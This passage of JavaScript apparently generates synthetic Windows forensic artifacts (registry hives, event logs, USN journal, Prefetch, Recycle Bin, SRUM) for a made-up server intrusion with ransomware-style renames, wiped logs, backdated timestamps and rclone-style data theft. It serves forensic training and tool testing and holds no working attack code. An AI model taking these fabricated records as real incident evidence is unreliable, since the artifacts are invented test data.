        const doc = (byName.get(name.toLowerCase()) || []).find((o) => o.folder.startsWith("Example Ltd\\")), path = doc ? doc.folder.slice(12) + "\\" + name : name.startsWith("passwords") ? "IT\\Admin\\" + name : "";
        to = { ...(path ? target(path) : { target: `C:\\${home(who)}\\Documents\\${name}.docx` }), size: doc ? Math.round(doc.bytes) : 31e3, created: doc ? seconds(doc.created) : t - 9e5, modified: doc ? seconds(doc.changed) : t - 9e5, accessed: t };
        if (path) jump.push({ ...to, who, path: to.target, t, count: 1, machine: "fs01" });
        of(shown, who).push({ t, url: (to.target.startsWith("\\\\") ? "file:" : "file:///") + encodeURI(to.target.replaceAll("\\", "/")).replaceAll("#", "%23") });
      }
      if (to && links) put(r.folder, r.name, links.shortcut({ machine: "fs01", ...to }));
      if (!who || r.created < "2026-03-01") continue;
      if (folder) of(bags, who).push({ items: walk(folder), t });
      of(documents, who).push([t, name]);
    }
    for (const [items, t] of x.away) of(bags, x.actor).push({ items, t });
    if (links) for (const r of byName.get(RECENT_LIST.toLowerCase()) || []) {
      const away = x.opened.map((e) => ({ ...STICK, machine: "fs01", size: 48200, count: 1, created: e.t - 9e5, modified: e.t - 9e5, ...e }));
      put(r.folder, r.name, links.jumpList({ entries: [...jump.filter((e) => e.who === r.folder.split("\\")[1]), ...away].filter((e) => e.t <= seconds(r.changed)).sort((a, b) => b.t - a.t) }));
    }

    // ---- registry hives
    if (reg) {
      const config = SYS + "\\config", host = "%SystemRoot%\\System32\\svchost.exe -k ";
      const always = [["Spooler", "%SystemRoot%\\System32\\spoolsv.exe", built, 2, "Print Spooler"], ["W32Time", host + "LocalService", built, 3, "Windows Time"], ["wuauserv", host + "netsvcs -p", built, 3, "Windows Update"], ["LanmanServer", host + "netsvcs -p", built, 2, "Server"], ["W3SVC", host + "iissvcs", built, 2, "World Wide Web Publishing Service"],
        ["WinDefend", "\"C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\4.18.26010.5-0\\MsMpEng.exe\"", built, 2, "Microsoft Defender Antivirus Service"], ["MSSQLSERVER", "\"C:\\Program Files\\Microsoft SQL Server\\MSSQL15.MSSQLSERVER\\MSSQL\\Binn\\sqlservr.exe\" -sMSSQLSERVER", built, 2, "SQL Server"],
        ["ExampleBackup", `"${agent}" --service`, seconds("2024-02-02 17:50:00"), 2, "Example Backup Agent"], ["TeamViewer", "\"C:\\Program Files\\TeamViewer\\TeamViewer_Service.exe\"", seconds("2024-06-03 10:00:40"), 2, "TeamViewer"]];
      for (const [name, image, t, start, shown, type] of [...always, ...services]) system[SVC + name] = { t, values: { ImagePath: reg.expand(image), Start: start, Type: type || 0x10, ObjectName: "LocalSystem", ...(shown ? { DisplayName: shown } : {}) } };
      Object.assign(system, {
        Select: { values: { Current: 1, Default: 1, LastKnownGood: 1 } },
        [CS + "Control\\ComputerName\\ComputerName"]: { values: { ComputerName: "FS01" } },
        [CS + "Control\\TimeZoneInformation"]: { values: { TimeZoneKeyName: "UTC", Bias: 0, ActiveTimeBias: 0 } },
        [CS + "Control\\Windows"]: { values: { ShutdownTime: reg.fileTime(seconds("2026-03-01 06:58:00")) } },
        [CS + "Control\\Terminal Server"]: { values: { fDenyTSConnections: 0 } },
        [CS + "Control\\Terminal Server\\WinStations\\RDP-Tcp"]: { values: { PortNumber: 3389 } },
        [SVC + "bam"]: { t: built, values: { ImagePath: reg.expand("system32\\drivers\\bam.sys"), Start: 1, Type: 1 } },
      });
      // BAM: the last run of each program that ran in March, under the account that ran it.
      const own = { "psexesvc.exe": "SYSTEM", "ateraagent.exe": "SYSTEM", "screenconnect.clientservice.exe": "SYSTEM", "chrome.exe": J, "excel.exe": J, "outlook.exe": J, "winscp.exe": x.actor === J ? A : x.actor, ...x.owners };
      for (const [exe, { last }] of runs) {
        if (last < seconds("2026-03-01 00:00:00")) continue;
        const key = SVC + "bam\\State\\UserSettings\\" + SIDS[own[exe] || x.actor];
        (system[key] = system[key] || { values: { Version: 1, SequenceNumber: 9 } }).values[onDisk(placeOf(exe))] = reg.bam(last);
      }
      put(config, "SYSTEM", reg.hive({ keys: system, t: built }));

      const run = software[WCV + "Run"] || { t: built, values: {} };
      software[WCV + "Run"] = { t: run.t, values: { SecurityHealth: reg.expand("%windir%\\system32\\SecurityHealthSystray.exe"), ...run.values } };
      software[CV] = { values: { ProductName: "Windows Server 2019 Standard", CurrentBuildNumber: "17763", CurrentBuild: "17763", UBR: 6893, InstallDate: built, RegisteredOwner: "Example Ltd", CurrentVersion: "6.3" } };
      for (const who of new Set([J, S, A, B, ...(x.actor === "SYSTEM" ? [] : [x.actor])])) software[`${CV}\\ProfileList\\${SIDS[who]}`] = { values: { ProfileImagePath: reg.expand("C:\\Users\\" + who) } };
      put(config, "SOFTWARE", reg.hive({ keys: software, t: built }));
      sam["SAM\\Domains\\Account"] = { values: { V: reg.samMachine(...MACHINE) } };
      put(config, "SAM", reg.hive({ keys: sam, t: built }));

      for (const [who, { hand, keys }] of users) {
        const t = seconds(lineOf("NTUSER.DAT", home(who)).created), started = {}, names = of(documents, who).sort((a, b) => b[0] - a[0]);
        for (const exe of hand) {
          const run = runs.get(exe) || { first: 0, last: seconds(fileOf(exe).created) + 30 };
          started[reg.rot13(placeOf(exe))] = reg.userAssist({ count: run.first && run.last > run.first ? 3 : 1, focus: 4, focusMs: 180000, last: run.last });
        }
        const all = { "Control Panel\\Desktop": { values: { WallPaper: "C:\\Windows\\web\\wallpaper\\Windows\\img0.jpg" } }, ...keys, [EXPLORER + "UserAssist\\{CEBFF5CD-ACE2-4F4F-9178-9926F41749EA}\\Count"]: { values: { Version: 5, ...started } } };
        if (names.length) all[EXPLORER + "RecentDocs"] = { t: names[0][0], values: { MRUListEx: reg.mruList(names.map((_, i) => i)), ...Object.fromEntries(names.map(([, name], i) => [i, reg.recentDoc(name)])) } };
        put(home(who), "NTUSER.DAT", reg.hive({ keys: all, t }));
        const seen = bags.get(who) || [{ items: ["This PC", "C:\\", "Example Ltd", "Projects"], t: seconds("2026-02-24 10:20:00") }];
        put(local(who) + "\\Microsoft\\Windows", "UsrClass.dat", reg.hive({ keys: { ".txt": { values: { "": "txtfile" } }, ...reg.bag(seen.sort((a, b) => a.t - b.t)) }, t }));
      }

      // Amcache: the programs that arrived in the break-in, and when Windows first noted each.
      const noted = {};
      for (const r of all) {
        if (!r.name.endsWith(".exe") || r.created < "2026-03-01" || r.lost) continue;
        const run = runs.get(r.name.toLowerCase()), t = Math.max(run ? run.first : 0, seconds(r.created)) + 40;
        noted[`Root\\InventoryApplicationFile\\${r.name.toLowerCase()}|${hex(16).toLowerCase()}`] = { t, values: { LowerCaseLongPath: `c:\\${r.folder}\\${r.name}`.toLowerCase(), Name: r.name, FileId: "0000" + hex(40).toLowerCase(), Size: Math.round(r.bytes) } };
      }
      for (const [path, t, sha1, values] of drivers) noted[`Root\\InventoryDriverBinary\\${path.toLowerCase().replaceAll("\\", "/")}`] = { t, values: { DriverName: path.slice(path.lastIndexOf("\\") + 1), DriverId: "0000" + sha1, DriverSigned: "1", DriverIsKernelMode: "1", ImageSize: 57344, ...values } };
      put(W + "\\appcompat\\Programs", "Amcache.hve", reg.hive({ keys: { "Root\\InventoryApplicationFile": {}, "Root\\InventoryDriverBinary": {}, ...noted }, name: "{11517B7C-E79D-4e20-961B-75A811715ADD}", t: built }));
    }

    // ---- event logs. One that was emptied starts again there; the backup agent's copy stops when it was made.
    if (evtx) for (const [channel, events] of logs) {
      const name = channel.replace("/", "%4") + ".evtx", write = (folder, some) => put(folder, name, evtx.log({ channel, computer: "FS01.example.com", events: some }));
      events.sort((a, b) => a.t - b.t);
      if (!wiped || (channel !== "Security" && channel !== "System")) { write(LOGS, events); continue; }
      const copy = lineOf(name, PD + "\\Example Backup\\Logs");
      write(LOGS, events.filter((e) => e.t >= wiped));
      write(copy.folder, events.filter((e) => e.t <= seconds(copy.changed)));
    }

    // ---- tasks that were always there, PowerShell histories, browsers, the tools' own logs
    if (links) {
      for (const [name, command, args, author, runAs, trigger] of [["GoogleUpdateTaskMachineCore", "C:\\Program Files (x86)\\Google\\Update\\GoogleUpdate.exe", "/c", "", "SYSTEM", "daily"], ["MicrosoftEdgeUpdateTaskMachineUA", "C:\\Program Files (x86)\\Microsoft\\EdgeUpdate\\MicrosoftEdgeUpdate.exe", "/ua", "", "SYSTEM", "daily"],
        ["Adobe Acrobat Update Task", "C:\\Program Files (x86)\\Common Files\\Adobe\\ARM\\1.0\\AdobeARM.exe", "", "", "SYSTEM", "daily"], ["Backup nightly", agent, "--run nightly", account(A), account(B), { kind: "daily", at: seconds("2024-02-03 18:00:00") }]])
        put(TASKS, name, links.task({ name, date: seconds(lineOf(name, TASKS).created), author, command, args, runAs, trigger }));
      for (const [who, lines] of typedIn) put(lineOf("ConsoleHost_history.txt", roam(who) + "\\Microsoft\\Windows\\PowerShell\\PSReadLine").folder, "ConsoleHost_history.txt", lines.join("\r\n") + "\r\n");
    }
    const inOrder = (list) => list.sort((a, b) => a.t - b.t);
    // What Trawl's own collector adds: a note of itself, and its check of what is still set to run.
    const cell = (v) => (/[",]/.test(v) ? '"' + v.replaceAll('"', '""') + '"' : v);
    const own = (name, content) => out.push({ file: new File([content], name.split("/").pop()), path: name });
    own("collection.json", JSON.stringify({ tool: "trawl-collect", version: "made up", startedUtc: stampOf(ends).replace(" ", "T") + "Z", elevated: true, files: [], looked: [], notCollected: [], errors: [], notes: [] }));
    own("Live/persistence.csv", [["Rank", "Kind", "Name", "Runs", "Where", "Account", "SetUpUtc", "Signed", "Running", "Why", "TurnOff"], ...still.sort((a, b) => (a[0] === "first" ? 0 : 1) - (b[0] === "first" ? 0 : 1) || (a[6] < b[6] ? -1 : 1))].map((r) => r.map(cell).join(",")).join("\r\n") + "\r\n");
    if (browser && browser.settings) for (const who of webs.keys()) put(local(who) + "\\Google\\Chrome\\User Data\\Default", "Secure Preferences", browser.settings([
      { id: "ponmlkjihgfedcbaponmlkjihgfedcba", name: "Example Notes", version: "3.0", t: seconds("2023-08-08 10:00:00"), rights: ["storage"] }, ...added.filter(([one]) => one === who).map(([, x]) => x)]));
    if (browser) for (const [who, web] of webs) put(local(who) + "\\Google\\Chrome\\User Data\\Default", "History", browser.chrome({ visits: inOrder(web.visits), searches: inOrder(web.searches), downloads: inOrder(web.downloads) }));
    if (browser) for (const [who, visits] of helped) put(local(who) + "\\Temp\\QuickAssist\\EBWebView\\Default", "History", browser.chrome({ visits: inOrder(visits) }));
    if (text) {
      put("Program Files\\TeamViewer", "Connections_incoming.txt", text.teamviewerIn(inOrder(x.viewer)));
      put(W + "\\INF", "setupapi.dev.log", text.setupLog(inOrder([{ t: printer, id: "USBPRINT\\ExamplePrinter\\7&1a2b3c4d&0&USB001" }, ...devices])));
    }
    // SRUM is written over a small database made beforehand. If that has no room for these rows it says so, and the rest still stands.
    if (srum) try {
      put(SYS + "\\sru", "SRUDB.dat", srum.database({ usage: inOrder(usage), connections: [{ t: ends, start: seconds("2026-03-01 07:01:00") }] }));
    } catch (e) { console.warn("The demo's SRUM database could not be written.", e); }
    // Windows' own web history has the files each person opened in File Explorer, though nobody here uses Internet Explorer.
    if (srum && srum.webcache) try {
      for (const [who, files] of shown) put(local(who) + "\\Microsoft\\Windows\\WebCache", "WebCacheV01.dat", srum.webcache({ user: who, history: inOrder(files).slice(-srum.room.webcache.history) }));
    } catch (e) { console.warn("The demo's web cache could not be written.", e); }
    // User Access Logging goes back to the start of the year, far longer than the event logs: the staff on every
    // working day, each from their own machine, and that machine's own account beside them.
    if (srum && srum.ual) try {
      for (const [who, address, machine] of [[J, "10.0.0.21", "WS21$"], [S, "10.0.0.22", "WS22$"]]) for (let back = 76; back > 13; back--) {
        const t = midnight - back * DAY + 31500 + (back * 97) % 1500, week = new Date(t * 1000).getUTCDay();
        if (week === 0 || week === 6 || stampOf(t) < "2026-01-02") continue;
        reached(account(who), address, t + 600); reached("EXAMPLE\\" + machine, address, t, 2);
      }
      for (const back of [61, 40, 33, 12, 5]) reached(account(A), "10.0.0.15", midnight - back * DAY + 36000 + back * 60, 3);
      const clients = [...reach.values()].sort((a, b) => a.last - b.last);
      put(SYS + "\\LogFiles\\Sum", "Current.mdb", srum.ual({ clients, dns: [["10.0.0.15", "ws15"], ["10.0.0.21", "ws21"], ["10.0.0.22", "ws22"], ["10.0.0.31", "ws01"]]
        .filter(([address]) => clients.some((c) => c.address === address)).map(([address, host]) => ({ address, host: host + ".example.com" })) }));
      put(SYS + "\\LogFiles\\Sum", "SystemIdentity.mdb", srum.identity({ roles: ["File Server", "Web Server", "Print and Document Services"], system: [{ t: BUILT, host: "FS01", domain: "example.com" }] }));
    } catch (e) { console.warn("The demo's User Access Logging databases could not be written.", e); }
    return out;
  }

  function collection(id) {
    const kept = { rows: [], lost: 0 }, { name, text, logs: nixLogs } = listing(id, kept), { dir, chosen } = kept;
    // UAC gives the bodyfile under bodyfile/, and each log at the path it had.
    if (nixLogs) return [{ file: new File([text()], name, { type: "text/plain" }), path: "bodyfile/bodyfile.txt" },
      ...nixLogs.map(([path, content]) => ({ file: new File([content], path.slice(path.lastIndexOf("/") + 1)), path }))];
    const VOLUME = "\\VOLUME{01dc5f0a1b2c3d4e-6a7b8c9d}\\", ends = `2026-03-${two(Math.min(28, Number(chosen.days.match(/(\d+) Mar/g).pop().split(" ")[0]) + 1))} 23:59:59`;

    // The change journal: a record for each change to a name, oldest first. A change is written as it happens
    // and again when the file is closed.
    const changes = [];
    let usn = 4096;
    const change = (when, up, number, label, reason) => {
      const size = (60 + label.length * 2 + 7) & ~7, w = bytes(size);
      w.u32(0, size); w.u16(4, 2); w.u32(8, number); w.u16(14, 1); w.u32(16, up); w.u16(22, up === 5 ? 5 : 1); w.u64(24, usn += size); w.u64(32, fileTime(when));
      w.u32(40, reason); w.u32(52, 0x20); w.u16(56, label.length * 2); w.u16(58, 60); w.text(60, label);
      changes.push([seconds(when), changes.length, w.b]);
    };
    const made = (when, up, number, label) => { change(when, up, number, label, MADE); change(when, up, number, label, MADE | WROTE | CLOSE); };
    const later = (when, by) => stampOf(seconds(when) + by);
    let renamed = false;
    for (const r of kept.rows) {
      // Encrypted: written to, then renamed, which is the old name and then the new one.
      if (r.was) {
        change(r.changed, r.up, r.entry, r.was, WROTE | CLOSE);
        change(r.changed, r.up, r.entry, r.was, OLD);
        change(r.changed, r.up, r.entry, r.name, NEW);
        change(r.changed, r.up, r.entry, r.name, NEW | CLOSE);
        continue;
      }
      const from = r.flag === "back" && r.born ? r.born : r.created;
      if (from >= "2026-03-01" && from <= ends) {
        // An archive is written under another name and renamed when it is finished.
        if (!renamed && /\.(7z|rar|zip)$/.test(r.name)) {
          renamed = true;
          made(from, r.up, r.entry, r.name + ".tmp");
          change(later(from, 40), r.up, r.entry, r.name + ".tmp", OLD);
          change(later(from, 40), r.up, r.entry, r.name, NEW);
          change(later(from, 40), r.up, r.entry, r.name, NEW | CLOSE);
        } else made(from, r.up, r.entry, r.name);
        // A created time that was set back leaves its own record.
        if (r.flag === "back") change(later(from, 2), r.up, r.entry, r.name, TIMES | CLOSE);
      }
      if (r.changed > from && r.changed >= "2026-03-01" && r.changed <= ends) change(r.changed, r.up, r.entry, r.name, WROTE | CLOSE);
      if (r.flag === "gone" && r.changed >= "2026-03-01" && r.changed <= ends) {
        const soon = later(r.changed, 60 * between(8, 30));
        change(r.born || soon, r.up, r.entry, r.name, GONE | CLOSE);
      }
    }
    // What a machine does by itself all day.
    const temp = dir("Windows\\Temp"), fetch = dir("Windows\\Prefetch"), logs = dir("Windows\\System32\\winevt\\Logs");
    let spare = 900000;
    for (let t = seconds("2026-03-01 00:00:00"); t < seconds(ends); t += 3600) {
      for (let i = between(1, 4); i > 0; i--) {
        const when = stampOf(t + between(0, 3500)), label = `TMP${hex(6)}.tmp`, number = spare++;
        made(when, temp, number, label);
        change(later(when, between(1, 50)), temp, number, label, GONE | CLOSE);
      }
      change(stampOf(t + between(0, 3500)), fetch, 880000 + between(0, 40), `SVCHOST.EXE-${["6F2D4A10", "A3C81B77", "0E5B9C24"][between(0, 2)]}.pf`, WROTE | CLOSE);
      if (t % 10800 === 0) change(stampOf(t + between(0, 3500)), logs, 870001, "Security.evtx", WROTE | CLOSE);
    }
    changes.sort((x, y) => x[0] - y[0] || x[1] - y[1]);
    // Most of a real journal is empty and reads as zeros: 64 KB of that first.
    const journal = new File([new Uint8Array(65536), ...changes.map((c) => c[2])], "$J");

    // Prefetch: one file for each program that ran, with how often and its last eight runs.
    const out = [{ file: new File([text()], name, { type: "text/csv" }), path: name }, { file: journal, path: "C/$Extend/$J" }];
    const others = kept.rows.filter((r) => r.folder !== PF);
    for (const r of kept.rows.filter((x) => x.folder === PF && x.name.endsWith(".pf") && !x.lost)) {
      const cut = r.name.lastIndexOf("-"), exe = r.name.slice(0, cut), id8 = r.name.slice(cut + 1, -3);
      const first = seconds(r.created), last = seconds(r.changed), count = last > first ? between(2, 14) : 1, runs = Math.min(8, count);
      const at = from.get(r.name), own = others.find((o) => o.name.toUpperCase() === exe && (at === undefined || o.folder === at)), home = (own ? own.folder : PLACES[exe.toLowerCase()] || SYS).toUpperCase();
      // Its own file, what every program loads, and whatever else sits beside it.
      const names = [VOLUME + home + "\\" + exe, ...["NTDLL.DLL", "KERNEL32.DLL", "KERNELBASE.DLL"].map((dll) => VOLUME + "WINDOWS\\SYSTEM32\\" + dll),
        ...(own ? others.filter((o) => o.folder === own.folder && o !== own).slice(0, 6).map((o) => VOLUME + home + "\\" + o.name.toUpperCase()) : [])];
      const strings = names.join("\0") + "\0", w = bytes(296 + strings.length * 2);
      w.u32(0, 30); w.u32(4, 0x41434353); w.u32(8, 0x11); w.u32(12, w.b.length); w.text(16, exe.slice(0, 29)); w.u32(76, parseInt(id8, 16) || 0);
      w.u32(84, 296); w.u32(92, 296); w.u32(100, 296); w.u32(104, strings.length * 2); w.u32(108, w.b.length);
      for (let i = 0; i < runs; i++) w.u64(128 + i * 8, (Math.round(last - (runs > 1 ? (last - first) * i / (runs - 1) : 0)) + 11644473600) * 1e7);
      w.u32(200, count);
      w.text(296, strings);
      out.push({ file: new File([w.b], r.name), path: "C/Windows/Prefetch/" + r.name });
    }
    // Recycle Bin: what each deleted file was, when it went and where from.
    const WAS = { "7z": "C:\\Users\\Public\\Documents\\finance_export.7z", rar: "C:\\ProgramData\\staff_files.rar", exe: "C:\\Users\\Public\\rclone.exe" };
    for (const r of kept.rows.filter((x) => x.folder.startsWith("$Recycle.Bin\\") && x.name.startsWith("$I"))) {
      const ext = r.name.slice(r.name.lastIndexOf(".") + 1), path = WAS[ext] || "C:\\Users\\Public\\old." + ext, w = bytes(28 + (path.length + 1) * 2);
      w.u32(0, 2); w.u64(8, between(2e5, 4e8)); w.u64(16, fileTime(r.created)); w.u32(24, path.length + 1); w.text(28, path);
      out.push({ file: new File([w.b], r.name), path: `C/${r.folder.replaceAll("\\", "/")}/${r.name}` });
    }
    // And what the registry, the event logs, SRUM and the rest say of the same days.
    out.push(...records(kept));
    return out;
  }
  // A test's own case beside these: tools/ai_test/case.js makes one from a file of plain records.
  const beside = (make) => STORIES.push({ took: [2, 0, /^$/], steps: [], hidden: true, line: "", title: "A case", ...make({ server, add, ran, ranAt, lock, profile, home, local, roam, seconds, stampOf, RECENT_LIST, SHARED, PLACES, SIDS }) });
  return { beside, cells: [...cells.values()], stories: STORIES.filter((s) => !s.hidden).map(({ id, title, tag, days, line, steps }) => ({ id, title, tag, days, line, steps })), file, collection };
  // kit]
  // pii: return {
  // pii:   cells: [...cells.values()],
  // pii:   file: () => new File(["FullName,Length,LastWriteTimeUtc\r\n" + rows.map((r) => `"${r[0]}",${r[1]},${r[2]}`).join("\r\n")], "Made-up example.csv", { type: "text/csv" }),
  // pii: };
})();
